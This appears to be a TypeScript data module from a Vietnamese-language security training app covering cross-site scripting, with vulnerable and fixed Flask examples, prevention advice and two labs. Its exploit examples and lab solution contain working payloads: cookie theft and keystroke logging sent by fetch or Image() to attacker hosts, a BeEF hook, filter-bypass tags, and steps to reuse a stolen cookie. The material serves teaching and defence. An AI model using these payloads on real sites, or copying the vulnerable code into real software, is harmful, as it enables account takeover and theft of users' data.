import { VulnModule } from "../vulnerabilities";

export const xss: VulnModule = {
  id: "xss",
  title: "Cross-Site Scripting (XSS)",
  icon: "FileText",
  category: "Injection",
  severity: "High",
  owaspRef: "A03:2021 - Injection",
  description:
    "XSS xảy ra khi ứng dụng chèn dữ liệu không tin cậy vào trang web mà không validate hoặc encode đúng cách. Attacker có thể thực thi scripts trong browser của nạn nhân.",
  howItWorks: `Có 3 loại XSS chính:

1. Reflected XSS: Script độc hại nằm trong URL/request, server phản hồi lại cho browser.
2. Stored XSS: Script được lưu trong database, thực thi mỗi khi ai đó xem trang.
3. DOM-based XSS: Script được thực thi hoàn toàn ở client-side thông qua DOM manipulation.

Khi script thực thi trong browser nạn nhân, nó có toàn quyền truy cập cookies, session, DOM.`,
  impact: [
    "Đánh cắp session cookies → chiếm tài khoản",
    "Keylogging - ghi lại mọi phím người dùng nhấn",
    "Chuyển hướng đến trang phishing",
    "Thay đổi nội dung trang web (defacement)",
    "Phát tán malware",
    "Thực hiện hành động thay mặt người dùng (CSRF)",
  ],
  prevention: [
    "Output encoding theo context (HTML, JS, URL, CSS)",
    "Content Security Policy (CSP) headers",
    "Input validation (whitelist approach)",
    "HTTPOnly flag cho cookies",
    "Sử dụng frameworks có auto-escaping (React, Angular)",
  ],
  examples: [
    {
      title: "Guestbook - Stored XSS",
      vulnerableCode: `@app.route('/guestbook', methods=['GET', 'POST'])
def guestbook():
    if request.method == 'POST':
        name = request.form['name']
        message = request.form['message']
        # ❌ Lưu trực tiếp vào DB không sanitize
        db.execute("INSERT INTO guestbook (name, message) VALUES (?, ?)",
                   (name, message))
    entries = db.execute("SELECT * FROM guestbook").fetchall()
    # ❌ Template hiển thị raw HTML
    # Jinja2: {{ entry.message | safe }}  ← DANGEROUS!
    return render_template('guestbook.html', entries=entries)`,
      secureCode: `from markupsafe import escape

@app.route('/guestbook', methods=['GET', 'POST'])
def guestbook():
    if request.method == 'POST':
        name = escape(request.form['name'])
        message = escape(request.form['message'])
        # ✅ Sanitize trước khi lưu
        db.execute("INSERT INTO guestbook (name, message) VALUES (?, ?)",
                   (name, message))
    entries = db.execute("SELECT * FROM guestbook").fetchall()
    # ✅ Jinja2 auto-escaping: {{ entry.message }}
    return render_template('guestbook.html', entries=entries)

# Thêm CSP header
@app.after_request
def add_security_headers(response):
    response.headers['Content-Security-Policy'] = "default-src 'self'"
    response.headers['X-Content-Type-Options'] = 'nosniff'
    return response`,
      explanation:
        "Auto-escaping trong template engine chuyển đổi < > & \" ' thành HTML entities, ngăn browser parse chúng thành HTML/JS.",
      exploitExample: `# Basic XSS
<script>alert('XSS')</script>

# Cookie stealing
<script>
fetch('http://attacker.com/steal?c='+document.cookie)
</script>

# Keylogger
<script>
document.addEventListener('keypress', function(e) {
  fetch('http://attacker.com/log?key='+e.key);
});
</script>

# BeEF hook
<script src="http://attacker:3000/hook.js"></script>

# Filter bypass
<img src=x onerror="alert('XSS')">
<svg onload="alert('XSS')">
<body onload="alert('XSS')">
<input autofocus onfocus="alert('XSS')">`,
    },
    {
      title: "Search - Reflected XSS",
      vulnerableCode: `@app.route('/search')
def search():
    query = request.args.get('q', '')
    # ❌ Reflected trực tiếp vào response
    return f'<h1>Kết quả tìm kiếm cho: {query}</h1>'`,
      secureCode: `from markupsafe import escape

@app.route('/search')
def search():
    query = request.args.get('q', '')
    # ✅ Escape output
    safe_query = escape(query)
    return f'<h1>Kết quả tìm kiếm cho: {safe_query}</h1>'`,
      explanation:
        "Mọi user input hiển thị lại trên trang phải được escape để ngăn XSS.",
      exploitExample: `# Craft malicious URL
http://target.com/search?q=<script>document.location='http://attacker.com/steal?c='+document.cookie</script>

# Encoded version (URL encode)
http://target.com/search?q=%3Cscript%3Ealert(1)%3C/script%3E

# Gửi URL cho nạn nhân qua email, chat, etc.`,
    },
  ],
  relatedTools: ["BeEF", "Burp Suite", "XSStrike", "OWASP ZAP"],
  labs: [
    {
      id: "xss-lab-1",
      title: "XSS Lab 1: Stored XSS trong Guestbook",
      difficulty: "Beginner",
      category: "XSS",
      description:
        "Inject script vào guestbook để nó thực thi mỗi khi có người xem trang.",
      objective: "Chèn một script alert() vào guestbook entry.",
      hints: [
        "Thử nhập HTML tags vào message field",
        "Nếu HTML render được, thử <script> tag",
        "Kiểm tra xem message có bị escape không",
      ],
      solution: `Name: Hacker
Message: <script>alert('XSS')</script>

Mỗi khi ai đó mở trang guestbook, alert box sẽ hiện lên.`,
      tools: ["Browser", "Browser DevTools"],
      steps: [
        "Mở trang guestbook",
        "Post một message bình thường",
        "Post message với HTML: <b>bold</b>",
        "Nếu bold hiển thị, inject <script>alert(1)</script>",
        "Verify script chạy khi reload trang",
      ],
    },
    {
      id: "xss-lab-2",
      title: "XSS Lab 2: Cookie Stealing với XSS",
      difficulty: "Intermediate",
      category: "XSS",
      description:
        "Sử dụng XSS để đánh cắp session cookie và gửi về attacker server.",
      objective: "Capture session cookie của victim thông qua stored XSS.",
      hints: [
        "Sử dụng document.cookie để đọc cookies",
        "Dùng fetch() hoặc Image() để gửi data ra ngoài",
        "Set up listener trên attacker machine",
      ],
      solution: `# Payload
<script>
new Image().src="http://attacker:8000/steal?c="+document.cookie;
</script>

# Trên attacker machine:
python3 -m http.server 8000
# Hoặc netcat:
nc -lvnp 8000`,
      tools: ["Browser", "Python HTTP Server", "Netcat", "BeEF"],
      steps: [
        "Set up listener trên attacker machine",
        "Inject cookie-stealing payload vào guestbook",
        "Đợi victim truy cập trang",
        "Kiểm tra logs trên attacker server",
        "Sử dụng stolen cookie để impersonate victim",
      ],
    },
  ],
  references: [
    {
      title: "OWASP XSS Prevention",
      url: "https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html",
    },
    {
      title: "PortSwigger XSS",
      url: "https://portswigger.net/web-security/cross-site-scripting",
    },
  ],
};
